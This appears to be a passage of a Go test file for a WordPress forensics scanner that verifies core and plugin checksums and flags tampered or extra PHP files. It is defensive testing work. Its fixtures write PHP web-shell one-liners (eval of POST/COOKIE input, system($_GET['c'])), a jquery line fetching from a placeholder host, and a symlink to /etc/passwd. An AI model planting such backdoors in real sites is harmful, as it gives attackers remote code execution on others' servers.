package acctforensics

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/md5"
	"encoding/hex"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func md5hex(s string) string {
	h := md5.Sum([]byte(s))
	return hex.EncodeToString(h[:])
}

// fakeSource serves fixed sets; a missing key is "none published".
type fakeSource struct {
	core    map[string]map[string][]string // version_locale
	plugins map[string]map[string][]string // slug/version
	themes  map[string]map[string][]string // slug/version
	err     error
}

func (f *fakeSource) Core(_ context.Context, v, l string) (map[string][]string, error) {
	return f.core[v+"_"+l], f.err
}

func (f *fakeSource) Theme(_ context.Context, slug, v string) (map[string][]string, error) {
	return f.themes[slug+"/"+v], f.err
}

func (f *fakeSource) Plugin(_ context.Context, slug, v string) (map[string][]string, error) {
	return f.plugins[slug+"/"+v], f.err
}

// checksumFixture: one install whose core and akismet match their sets,
// then the test tampers with files.
func checksumFixture(t *testing.T) (*fixture, *fakeSource) {
	f := newFixture(t)
	core := map[string]string{
		"index.php":                    "<?php require 'wp-blog-header.php';",
		"wp-login.php":                 "<?php // login",
		"wp-admin/admin.php":           "<?php // core",
		"wp-includes/version.php":      "<?php\n$wp_version = '6.5.2';\n$wp_local_package = 'el';\n",
		"wp-includes/js/jquery.min.js": "/* jquery */",
		"wp-includes/css/x.css":        "body{}",
		"wp-content/index.php":         "<?php // Silence",
	}
	sums := map[string][]string{}
	for rel, body := range core {
		f.write(filepath.Join("public_html", rel), body)
		sums[rel] = []string{md5hex(body)}
	}
	sums["readme.html"] = []string{md5hex("gone")} // missing on disk
	f.write("public_html/wp-config.php", "<?php define('DB_NAME','acme_wp'); $table_prefix='wp_';")
	plugin := map[string]string{
		"akismet.php":       "<?php\n/*\nPlugin Name: Akismet\nVersion: 5.3\n*/",
		"class.akismet.php": "<?php // class",
		"readme.txt":        "=== Akismet ===",
	}
	psums := map[string][]string{}
	for rel, body := range plugin {
		f.write(filepath.Join("public_html/wp-content/plugins/akismet", rel), body)
		psums[rel] = []string{"0000", md5hex(body)} // a rebuilt release lists two
	}
	f.write("public_html/wp-content/plugins/premium/premium.php", "<?php\n/* Plugin Name: Premium\n * Version: 2.0 */")
	return f, &fakeSource{
		core:    map[string]map[string][]string{"6.5.2_el": sums},
		plugins: map[string]map[string][]string{"akismet/5.3": psums},
	}
}

func TestChecksums_CleanInstall(t *testing.T) {
	f, src := checksumFixture(t)
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if len(r.Installs) != 1 || r.Truncated {
		t.Fatalf("report = %+v", r)
	}
	ic := r.Installs[0]
	c := ic.Core
	if ic.WPVersion != "6.5.2" || ic.Locale != "el" || c.Unverified != "" || c.Checked != 6 || c.ModifiedCount != 0 || c.ExtraPHPCount != 0 || c.Missing != 1 {
		t.Fatalf("core = %+v (install %+v)", c, ic)
	}
	if len(ic.Plugins) != 2 || ic.Plugins[0].Slug != "akismet" || ic.Plugins[0].Version != "5.3" || ic.Plugins[0].Checked != 3 {
		t.Fatalf("plugins = %+v", ic.Plugins)
	}
	if len(ic.PluginsUnverified) != 1 || ic.PluginsUnverified[0] != "premium" {
		t.Fatalf("unverified = %v", ic.PluginsUnverified)
	}
	for _, fd := range r.Findings {
		if fd.Severity != "info" {
			t.Errorf("a clean install has a %s finding: %+v", fd.Severity, fd)
		}
	}
}

func TestChecksums_Tampering(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-includes/js/jquery.min.js", "/* jquery */;fetch('//x.example/s')")
	f.write("public_html/wp-includes/css/x.css", "body{color:red}")
	f.write("public_html/wp-includes/class-wp-cache.php", "<?php eval($_POST[1]);")
	f.write("public_html/wp-xmlrpc-old.php", "<?php system($_GET['c']);")
	f.write("public_html/wp-content/plugins/akismet/class.akismet.php", "<?php // class\n@eval($_COOKIE['k']);")
	f.write("public_html/wp-content/plugins/akismet/_inc/x.php", "<?php /* x */ include $_FILES['f']['tmp_name'];")
	if err := os.Remove(filepath.Join(f.home, "public_html/wp-admin/admin.php")); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink("/etc/passwd", filepath.Join(f.home, "public_html/wp-admin/admin.php")); err != nil {
		t.Fatal(err)
	}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []struct{ kind, sub string }{
		{"core_modified", "wp-admin/admin.php (a symlink"},
		{"core_extra_php", "wp-includes/class-wp-cache.php"},
		{"core_root_extra_php", "wp-xmlrpc-old.php"},
		{"core_modified_other", "x.css"},
		{"plugin_modified", "class.akismet.php"},
		{"plugin_extra_php", "_inc/x.php"},
		{"plugins_unverified", "premium"},
	} {
		if !hasChecksumFinding(r, want.kind, want.sub) {
			t.Errorf("missing finding %s ~ %q: %+v", want.kind, want.sub, r.Findings)
		}
	}
	if c := r.Installs[0].Core; c.ModifiedCount != 2 {
		t.Errorf("core modified = %v, want the symlink and jquery", c.Modified)
	}
	if hasChecksumFinding(r, "core_root_extra_php", "wp-config.php") {
		t.Error("wp-config.php is the site's own, not an extra")
	}
}

func hasChecksumFinding(r *ChecksumReport, kind, contains string) bool {
	for _, fd := range r.Findings {
		if fd.Kind == kind && strings.Contains(fd.Detail, contains) {
			return true
		}
	}
	return false
}

func TestChecksums_LocaleFallbackAndUnknowns(t *testing.T) {
	f, src := checksumFixture(t)
	src.core["6.5.2_en_US"] = src.core["6.5.2_el"]
	delete(src.core, "6.5.2_el")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true})
	if err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; !strings.Contains(c.Source, "en_US (no el checksums") || len(r.Installs[0].Plugins) != 0 {
		t.Fatalf("core = %+v plugins = %v", c, r.Installs[0].Plugins)
	}
	// A failed fetch is unknown, never clean.
	src.err = errors.New("dial tcp: timeout")
	r, _ = s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if !hasChecksumFinding(r, "core_unverified", "unavailable") {
		t.Fatalf("findings = %+v", r.Findings)
	}
	s.ChecksumSource = nil
	r, _ = s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if !hasChecksumFinding(r, "core_unverified", "no checksum source") {
		t.Fatalf("findings = %+v", r.Findings)
	}
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "nope"}); !errors.Is(err, ErrNoInstall) {
		t.Fatalf("unknown install: %v", err)
	}
	if r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "public_html"}); err != nil || len(r.Installs) != 1 {
		t.Fatalf("install by relative path: %v %+v", err, r)
	}
}

func TestChecksums_BudgetTruncates(t *testing.T) {
	f, src := checksumFixture(t)
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	s.ChecksumBudget = time.Nanosecond
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if !r.Truncated || r.Findings[0].Kind != "scan_truncated" || r.Installs[0].Core.Missing != 0 {
		t.Fatalf("truncated=%v findings=%+v core=%+v", r.Truncated, r.Findings, r.Installs[0].Core)
	}
}

func TestWPOrgSource_FetchParseCache(t *testing.T) {
	var hits atomic.Int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
		switch {
		case r.URL.Path == "/core/" && r.URL.Query().Get("version") == "6.5.2":
			w.Write([]byte(`{"checksums":{"index.php":"aa","wp-login.php":"bb"}}`))
		case r.URL.Path == "/core/" && r.URL.Query().Get("version") == "6.6":
			w.Write([]byte(`{"error":"rate limited"}`))
		case r.URL.Path == "/core/":
			w.Write([]byte(`{"checksums":false}`))
		case r.URL.Path == "/plugins/akismet/5.3.json":
			w.Write([]byte(`{"plugin":"akismet","files":{"a.php":{"md5":"11111111111111111111111111111111","sha256":"x"},"b.php":{"md5":["22222222222222222222222222222222","33333333333333333333333333333333"],"sha256":["y","z"]},"c.php":{"md5":null},"d.php":{"md5":{"x":1}}}}`))
		case r.URL.Path == "/plugins/broken/1.0.json":
			w.WriteHeader(http.StatusBadGateway)
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()
	s := &WPOrgSource{CacheDir: t.TempDir(), CoreURL: srv.URL + "/core/", PluginURL: srv.URL + "/plugins/"}
	ctx := context.Background()

	c, err := s.Core(ctx, "6.5.2", "en_US")
	if err != nil || len(c) != 2 || c["index.php"][0] != "aa" {
		t.Fatalf("core = %v %v", c, err)
	}
	if c, err := s.Core(ctx, "9.9", "en_US"); err != nil || c != nil {
		t.Fatalf("unknown release: %v %v", c, err)
	}
	p, err := s.Plugin(ctx, "akismet", "5.3")
	if err != nil || p["a.php"][0] != "11111111111111111111111111111111" || len(p["b.php"]) != 2 {
		t.Fatalf("plugin = %v %v", p, err)
	}
	// A file whose md5 is not usable stays the release's, with no sum.
	if c, ok := p["c.php"]; !ok || len(c) != 0 {
		t.Fatalf("null md5: %v %v", c, ok)
	}
	if d, ok := p["d.php"]; !ok || len(d) != 0 {
		t.Fatalf("object md5: %v %v", d, ok)
	}
	// An answer with no checksums key is not "none published".
	if c, err := s.Core(ctx, "6.6", "en_US"); err == nil || c != nil {
		t.Fatalf("error object read as %v %v", c, err)
	}
	if _, err := os.Stat(filepath.Join(s.CacheDir, "core", "en_US", "6.6.json")); !os.IsNotExist(err) {
		t.Fatalf("an unknown answer was cached: %v", err)
	}
	if p, err := s.Plugin(ctx, "premium", "2.0"); err != nil || p != nil {
		t.Fatalf("404: %v %v", p, err)
	}
	if _, err := s.Plugin(ctx, "broken", "1.0"); err == nil {
		t.Fatal("a 502 is an error, not none published")
	}
	if _, err := s.Plugin(ctx, "../x", "1.0"); err == nil {
		t.Fatal("a slug with a path must be refused")
	}
	n := hits.Load()
	// Cached: sets and "none" (within its TTL) are not fetched again.
	s.Core(ctx, "6.5.2", "en_US")
	s.Plugin(ctx, "akismet", "5.3")
	s.Plugin(ctx, "premium", "2.0")
	if hits.Load() != n {
		t.Fatalf("cache missed: %d fetches after %d", hits.Load(), n)
	}
	s.NoneTTL = time.Nanosecond
	s.Plugin(ctx, "premium", "2.0")
	if hits.Load() != n+1 {
		t.Fatal("an expired none must be fetched again")
	}
	if st, err := os.Stat(filepath.Join(s.CacheDir, "plugins")); err != nil || st.Mode().Perm() != 0o700 {
		t.Fatalf("cache dir: %v %v", st, err)
	}
}

func TestPHPCode(t *testing.T) {
	for _, tc := range []struct {
		in   string
		code string
	}{
		{"<?php // Silence is golden.", ""},
		{"<?php\n/* a */ # b\n// c ?>\n", ""},
		{"Kangaroos cannot jump here", ""},
		{"<?php /* unterminated eval(", ""},
		{"<?php // x ?> <?php eval($_POST[1]);", "eval($_POST[1]);"},
		{"<?php echo '//not a comment';", "echo '//not a comment';"},
		{"<?php $a = \"it's /* here */\"; ", "$a = \"it's /* here */\";"},
		{"<?= $x ?>", "echo $x"},
		{"<?php #[Attr] function f(){}", "#[Attr] function f(){}"},
		{"<? eval($x);", "eval($x);"},
		// PHP ends a line comment at \r too (old Mac line endings).
		{"<?php // x\reval($_REQUEST['c']);", "eval($_REQUEST['c']);"},
		{"<?php # x\r\neval($y);", "eval($y);"},
	} {
		if code, _ := phpCode([]byte(tc.in)); code != tc.code {
			t.Errorf("phpCode(%q) = %q, want %q", tc.in, code, tc.code)
		}
	}
}

func TestChecksums_ExtraFilesThatAreNotImplants(t *testing.T) {
	f, src := checksumFixture(t)
	// Directory guards (no PHP code), a long HTML page (could be phishing),
	// Wordfence's loader as written and with code appended.
	f.write("public_html/wp-content/plugins/akismet/storage/index.php", "Kangaroos cannot jump here")
	f.write("public_html/wp-content/plugins/akismet/_inc/index.php", "<?php\n// Silence is golden.\n")
	f.write("public_html/wp-content/plugins/akismet/_inc/page.php", "<html>"+strings.Repeat("<form>login</form>", 30)+"</html>")
	// Wordfence's template (wordfenceClass::getWAFBootstrapContent), as
	// rendered for a root install with no previous auto_prepend_file.
	const wf = "<?php\n// Before removing this file, please verify the PHP ini setting `auto_prepend_file` does not point to this.\n\n" +
		"if (file_exists(__DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php')) {\n" +
		"\tdefine(\"WFWAF_LOG_PATH\", __DIR__.'/wp-content/wflogs/');\n" +
		"\tinclude_once __DIR__.'/wp-content/plugins/wordfence/waf/bootstrap.php';\n}"
	f.write("public_html/wordfence-waf.php", wf)
	f.write("public_html/wp-includes/wp-tmp.php", "<?php")
	// The wordfence plugin the loader includes, compared clean.
	wfp := map[string]string{
		"wordfence.php":     "<?php\n/*\nPlugin Name: Wordfence Security\nVersion: 7.11\n*/",
		"waf/bootstrap.php": "<?php // waf",
	}
	wsums := map[string][]string{}
	for rel, body := range wfp {
		f.write(filepath.Join("public_html/wp-content/plugins/wordfence", rel), body)
		wsums[rel] = []string{md5hex(body)}
	}
	src.plugins["wordfence/7.11"] = wsums
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	ak := r.Installs[0].Plugins[0]
	if ak.ExtraStubCount != 2 || ak.ExtraPHPCount != 1 || ak.ExtraPHP[0] != "_inc/page.php" {
		t.Fatalf("akismet extras: stub %v, php %v", ak.ExtraStub, ak.ExtraPHP)
	}
	if c := r.Installs[0].Core; len(c.ExtraKnown) != 1 || c.ExtraPHPCount != 1 || c.ExtraPHP[0] != "wp-includes/wp-tmp.php" {
		t.Fatalf("core extras: known %v, php %v", c.ExtraKnown, c.ExtraPHP)
	}
	if !hasChecksumFinding(r, "core_extra_known", "Wordfence") || !hasChecksumFinding(r, "plugin_extra_stub", "akismet") {
		t.Errorf("findings: %+v", r.Findings)
	}

	// Older releases wrote the absolute path.
	f.write("public_html/wordfence-waf.php", strings.ReplaceAll(wf, "__DIR__.'", "'"+filepath.Join(f.home, "public_html")))
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if !hasChecksumFinding(r, "core_extra_known", "Wordfence") {
		t.Errorf("the absolute-path loader is not known: %+v", r.Findings)
	}

	for name, body := range map[string]string{
		"code appended": wf + "\neval($_POST[1]);\n",
		// The variant that includes the previous auto_prepend_file runs an
		// arbitrary file: reported.
		"previous prepend":  strings.Replace(wf, "\n\nif", "\nif (file_exists('/tmp/x.php')) {\n\tinclude_once '/tmp/x.php';\n}\nif", 1),
		"interpolated path": strings.Replace(wf, "__DIR__.'/wp-content/wflogs/'", "\"{${system($_GET[1])}}\"", 1),
		// The include must be the install's own wordfence plugin.
		"uploads path":           strings.ReplaceAll(wf, "/wp-content/plugins/wordfence", "/wp-content/uploads/x/plugins/wordfence"),
		"uploads as content dir": strings.ReplaceAll(wf, "/wp-content/plugins/wordfence", "/uploads/plugins/wordfence"),
		"dotdot":                 strings.ReplaceAll(wf, "/wp-content/plugins/wordfence", "/../plugins/wordfence"),
		"other absolute dir":     strings.ReplaceAll(wf, "__DIR__.'", "'/tmp"),
		"different include":      strings.Replace(wf, "include_once __DIR__.'/wp-content/plugins/wordfence", "include_once __DIR__.'/wp-content/plugins/wordfencx", 1),
	} {
		f.write("public_html/wordfence-waf.php", body)
		if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
			t.Fatal(err)
		}
		if !hasChecksumFinding(r, "core_root_extra_php", "wordfence-waf.php") {
			t.Errorf("%s: not reported: %+v", name, r.Findings)
		}
	}
}

func TestChecksums_OldCoreFiles(t *testing.T) {
	f, src := checksumFixture(t)
	uc := "<?php\n$_old_files = array(\n\t// 2.0\n\t'wp-admin/import-b2.php',\n);\n" +
		"$_old_requests_files = array(\n\t'Requests_Auth' => 'wp-includes/Requests/Auth.php',\n);\n$_new_bundled_files = array();\n"
	f.write("public_html/wp-admin/includes/update-core.php", uc)
	src.core["6.5.2_el"]["wp-admin/includes/update-core.php"] = []string{md5hex(uc)}
	// Leftovers predate the install's version.php.
	past := time.Now().Add(-48 * time.Hour)
	for _, rel := range []string{"wp-admin/import-b2.php", "wp-includes/Requests/Auth.php"} {
		p := f.write("public_html/"+rel, "<?php // old")
		if err := os.Chtimes(p, past, past); err != nil {
			t.Fatal(err)
		}
	}
	f.write("public_html/wp-includes/Requests/shell.php", "<?php eval($_POST[1]);")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	c := r.Installs[0].Core
	if c.OldFilesCount != 2 || c.ExtraPHPCount != 1 || c.ExtraPHP[0] != "wp-includes/Requests/shell.php" {
		t.Fatalf("old %v, extra %v", c.OldFiles, c.ExtraPHP)
	}
	if !hasChecksumFinding(r, "core_old_file", "import-b2.php") && !hasChecksumFinding(r, "core_old_file", "Auth.php") {
		t.Errorf("findings: %+v", r.Findings)
	}
	for _, fd := range r.Findings {
		if fd.Kind == "core_old_file" && fd.Severity != "medium" {
			t.Errorf("core_old_file is %s, want medium", fd.Severity)
		}
	}

	// An old name written after version.php is an extra like any other.
	f.write("public_html/wp-admin/import-b2.php", "<?php eval($_POST[1]);")
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.OldFilesCount != 1 || c.ExtraPHPCount != 2 {
		t.Fatalf("a fresh file under an old name: old %v, extra %v", c.OldFiles, c.ExtraPHP)
	}
	if !hasChecksumFinding(r, "core_extra_php", "") {
		t.Errorf("findings: %+v", r.Findings)
	}
	p := filepath.Join(f.home, "public_html/wp-admin/import-b2.php")
	if err := os.Chtimes(p, past, past); err != nil {
		t.Fatal(err)
	}

	// An update-core.php that is not the release's own lists nothing.
	f.write("public_html/wp-admin/includes/update-core.php", strings.Replace(uc, "array();", "array('wp-includes/Requests/shell.php');", 1))
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if c := r.Installs[0].Core; c.OldFilesCount != 0 || c.ExtraPHPCount != 3 {
		t.Fatalf("a modified update-core.php was trusted: old %v, extra %v", c.OldFiles, c.ExtraPHP)
	}
}

func TestChecksums_NotHashedAndSkipsAreReported(t *testing.T) {
	f, src := checksumFixture(t)
	// A release file padded past the hash limit, a symlinked plugin, a
	// single-file plugin, and the core's own file at the plugins root.
	big := "<?php eval($_POST[1]); /*" + strings.Repeat("A", maxHashSize) + "*/"
	f.write("public_html/wp-login.php", big)
	if err := os.Symlink("/tmp", filepath.Join(f.home, "public_html/wp-content/plugins/linked")); err != nil {
		t.Fatal(err)
	}
	f.write("public_html/wp-content/plugins/single.php", "<?php /* Plugin Name: Single */")
	f.write("public_html/wp-content/plugins/hello.php", "<?php // Hello Dolly, changed")
	src.core["6.5.2_el"]["wp-content/plugins/hello.php"] = []string{md5hex("<?php // Hello Dolly")}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	c := r.Installs[0].Core
	if c.NotHashedCount != 1 || c.notHashedCode != 1 || !strings.Contains(c.NotHashed[0], "wp-login.php") {
		t.Fatalf("not hashed = %v", c.NotHashed)
	}
	if !hasChecksumFinding(r, "core_not_hashed", "wp-login.php") {
		t.Errorf("no core_not_hashed: %+v", r.Findings)
	}
	for _, fd := range r.Findings {
		if fd.Kind == "core_not_hashed" && fd.Severity != "medium" {
			t.Errorf("an unhashed code file is %s", fd.Severity)
		}
	}
	if !hasChecksumFinding(r, "core_modified", "hello.php") {
		t.Errorf("the core's hello.php was not compared: %+v", r.Findings)
	}
	un := strings.Join(r.Installs[0].PluginsUnverified, ",")
	if !strings.Contains(un, "linked") || !strings.Contains(un, "single.php") || strings.Contains(un, "hello.php") {
		t.Errorf("unverified = %s", un)
	}
}

func TestChecksums_SourceDownStaysInBudget(t *testing.T) {
	f, _ := checksumFixture(t)
	for i := 0; i < 20; i++ {
		f.write(filepath.Join("public_html/wp-content/plugins", "p"+string(rune('a'+i)), "p.php"), "<?php\n/* Plugin Name: P\n * Version: 1.0 */")
	}
	hang := &hangSource{}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = hang
	s.ChecksumBudget = 2 * time.Second
	start := time.Now()
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if el := time.Since(start); el > 3*time.Second {
		t.Fatalf("took %v with a 2 s budget", el)
	}
	if n := hang.calls.Load(); n != 1 {
		t.Errorf("source asked %d times, want once", n)
	}
	if r.Installs[0].Core.Unverified == "" {
		t.Errorf("core reads as verified")
	}
}

// hangSource answers nothing until the context ends, then fails like an
// unreachable host.
type hangSource struct{ calls atomic.Int32 }

func (h *hangSource) Core(ctx context.Context, _, _ string) (map[string][]string, error) {
	h.calls.Add(1)
	select {
	case <-ctx.Done():
		return nil, ctx.Err()
	case <-time.After(time.Second):
		return nil, &url.Error{Op: "Get", URL: "https://api.wordpress.org/", Err: errors.New("dial tcp: i/o timeout")}
	}
}

func (h *hangSource) Plugin(ctx context.Context, _, _ string) (map[string][]string, error) {
	return h.Core(ctx, "", "")
}

func TestWPOrgRedirect(t *testing.T) {
	via := []*http.Request{{}}
	for u, ok := range map[string]bool{
		"https://downloads.wordpress.org/x":   true,
		"https://wordpress.org/x":             true,
		"http://downloads.wordpress.org/x":    false,
		"https://evilwordpress.org/x":         false,
		"https://wordpress.org.example.com/x": false,
	} {
		req, _ := http.NewRequest(http.MethodGet, u, nil)
		if err := wporgRedirect(req, via); (err == nil) != ok {
			t.Errorf("%s: err = %v", u, err)
		}
	}
}

func TestChecksums_RootCrowdDoesNotHideCoreTreeExtras(t *testing.T) {
	f, src := checksumFixture(t)
	for i := 0; i < listCap+20; i++ {
		f.write(fmt.Sprintf("public_html/app%03d.php", i), "<?php run();")
	}
	f.write("public_html/wp-includes/zz-shell.php", "<?php eval($_POST[1]);")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	c := r.Installs[0].Core
	if c.ExtraPHPCount != 1 || c.ExtraPHPRootCount != listCap+20 || len(c.ExtraPHPRoot) != listCap {
		t.Fatalf("tree %d %v, root %d", c.ExtraPHPCount, c.ExtraPHP, c.ExtraPHPRootCount)
	}
	if !hasChecksumFinding(r, "core_extra_php", "zz-shell.php") || !hasChecksumFinding(r, "core_extra_php_capped", "") {
		t.Errorf("findings: %+v", r.Findings)
	}
}

func TestChecksums_InstallNamedButNotDiscovered(t *testing.T) {
	f, src := checksumFixture(t)
	// Past the discovery depth: only the direct probe finds it.
	deep := "a/b/c/d/e/f/g/site"
	f.write(deep+"/wp-includes/version.php", "<?php\n$wp_version = '6.5.2';\n")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	for _, in := range []string{deep, filepath.Join(f.home, deep)} {
		r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: in, NoPlugins: true})
		if err != nil {
			t.Fatalf("%s: %v", in, err)
		}
		if len(r.Installs) != 1 || r.Installs[0].Path != filepath.Join(f.home, deep) || r.Installs[0].WPVersion != "6.5.2" {
			t.Fatalf("%s: %+v", in, r.Installs)
		}
	}
	for _, in := range []string{"a/b", "../acme/public_html", "/etc", filepath.Join(f.home, "nope")} {
		if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: in}); !errors.Is(err, ErrNoInstall) {
			t.Errorf("%s: err = %v, want ErrNoInstall", in, err)
		}
	}
	if err := os.Symlink(filepath.Join(f.home, "public_html"), filepath.Join(f.home, "linked")); err != nil {
		t.Fatal(err)
	}
	if _, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme", Install: "linked"}); !errors.Is(err, ErrNoInstall) {
		t.Errorf("a symlinked install was followed: %v", err)
	}
}

func TestChecksums_FileWithNoUsableSum(t *testing.T) {
	f, src := checksumFixture(t)
	src.plugins["akismet/5.3"]["class.akismet.php"] = []string{}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	ak := r.Installs[0].Plugins[0]
	if ak.ExtraPHPCount != 0 || ak.ModifiedCount != 0 || ak.NotHashedCount != 1 {
		t.Fatalf("akismet = %+v", ak.SetCheck)
	}
	if !hasChecksumFinding(r, "plugin_not_hashed", "class.akismet.php") {
		t.Errorf("findings: %+v", r.Findings)
	}
}

// parseFailSource fails one plugin's parse and serves the rest.
type parseFailSource struct {
	*fakeSource
	calls atomic.Int32
}

func (p *parseFailSource) Plugin(ctx context.Context, slug, v string) (map[string][]string, error) {
	p.calls.Add(1)
	if slug == "akismet" {
		return nil, errors.New("downloads.wordpress.org: unexpected end of JSON input")
	}
	return p.fakeSource.Plugin(ctx, slug, v)
}

func TestChecksums_ParseErrorDoesNotTripTheBreaker(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-content/plugins/zzz/zzz.php", "<?php\n/* Plugin Name: Z\n * Version: 1.0 */")
	ps := &parseFailSource{fakeSource: src}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = ps
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if n := ps.calls.Load(); n != 3 {
		t.Errorf("plugin fetches = %d, want 3 (akismet, premium, zzz)", n)
	}
	for _, pc := range r.Installs[0].Plugins {
		if strings.Contains(pc.Unverified, "unreachable") {
			t.Errorf("%s: %s", pc.Slug, pc.Unverified)
		}
	}
}

// knownSource also answers whether a slug is a wordpress.org plugin.
type knownSource struct {
	*fakeSource
	known map[string]bool
}

func (k *knownSource) PluginKnown(_ context.Context, slug string) (bool, error) {
	return k.known[slug], nil
}

func TestChecksums_StubsAreNotMarkupOrHiddenCode(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-content/plugins/akismet/cache.php", "<?php // x\reval($_REQUEST['c']);")
	f.write("public_html/wp-content/plugins/akismet/go.php", `<meta http-equiv="refresh" content="0;url=https://x.example/">`)
	f.write("public_html/wp-content/plugins/akismet/old.php", `<script language="php">eval($_POST[1]);</script>`)
	f.write("public_html/wp-content/plugins/akismet/index.php", "<?php\n// Silence is golden.\n")
	s := f.scanner(os.Getuid())
	s.ChecksumSource = src
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	ak := r.Installs[0].Plugins[0]
	if ak.ExtraPHPCount != 3 || ak.ExtraStubCount != 1 || ak.ExtraStub[0] != "index.php" {
		t.Fatalf("extra %v, stub %v", ak.ExtraPHP, ak.ExtraStub)
	}
}

func TestChecksums_VersionDodges(t *testing.T) {
	f, src := checksumFixture(t)
	ks := &knownSource{fakeSource: src, known: map[string]bool{"akismet": true}}
	s := f.scanner(os.Getuid())
	s.ChecksumSource = ks

	// An added header file with another version does not choose the set.
	f.write("public_html/wp-content/plugins/akismet/aaa.php", "<?php\n/* Plugin Name: A\n * Version: 9.9 */")
	f.write("public_html/wp-content/plugins/akismet/class.akismet.php", "<?php // class\n@eval($_COOKIE['k']);")
	r, err := s.Checksums(context.Background(), ChecksumOptions{User: "acme"})
	if err != nil {
		t.Fatal(err)
	}
	if ak := r.Installs[0].Plugins[0]; ak.Version != "5.3" || ak.ModifiedCount != 1 {
		t.Fatalf("akismet = %s %+v", ak.Version, ak.SetCheck)
	}

	// A changed Version header on a known slug is medium, not info.
	f.write("public_html/wp-content/plugins/akismet/akismet.php", "<?php\n/*\nPlugin Name: Akismet\nVersion: 5.3.99\n*/")
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme"}); err != nil {
		t.Fatal(err)
	}
	if !hasChecksumFinding(r, "plugin_unknown_version", "akismet") {
		t.Errorf("findings: %+v", r.Findings)
	}
	for _, fd := range r.Findings {
		if fd.Kind == "plugin_unknown_version" && (fd.Severity != "medium" || strings.Contains(fd.Detail, "premium:")) {
			t.Errorf("%+v", fd)
		}
		if fd.Kind == "plugin_unknown_version" && strings.Contains(fd.Detail, "plugin premium") {
			t.Errorf("an unknown slug is not a dodge: %+v", fd)
		}
	}

	// A core version that reads as a release but has no set is medium.
	f.write("public_html/wp-includes/version.php", "<?php\n$wp_version = '6.5.99';\n")
	if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true}); err != nil {
		t.Fatal(err)
	}
	if !hasChecksumFinding(r, "core_unknown_release", "6.5.99") || hasChecksumFinding(r, "core_unverified", "") {
		t.Errorf("findings: %+v", r.Findings)
	}
	// Any version with no set is medium: a suffix ("-src", "-beta1") and
	// an unreadable one dodge the compare as well.
	for _, v := range []string{"'6.6-beta1'", "'6.5.2-src'", "'abc'", "$x"} {
		f.write("public_html/wp-includes/version.php", "<?php\n$wp_version = "+v+";\n")
		if r, err = s.Checksums(context.Background(), ChecksumOptions{User: "acme", NoPlugins: true}); err != nil {
			t.Fatal(err)
		}
		if !hasChecksumFinding(r, "core_unknown_release", "") || hasChecksumFinding(r, "core_unverified", "") {
			t.Errorf("%s: findings: %+v", v, r.Findings)
		}
	}
}

func TestChecksums_ExtraPHPSymlinks(t *testing.T) {
	f, src := checksumFixture(t)
	f.write("public_html/wp-content/uploads/2026/img.jpg", "<?php eval($_POST[1]);")
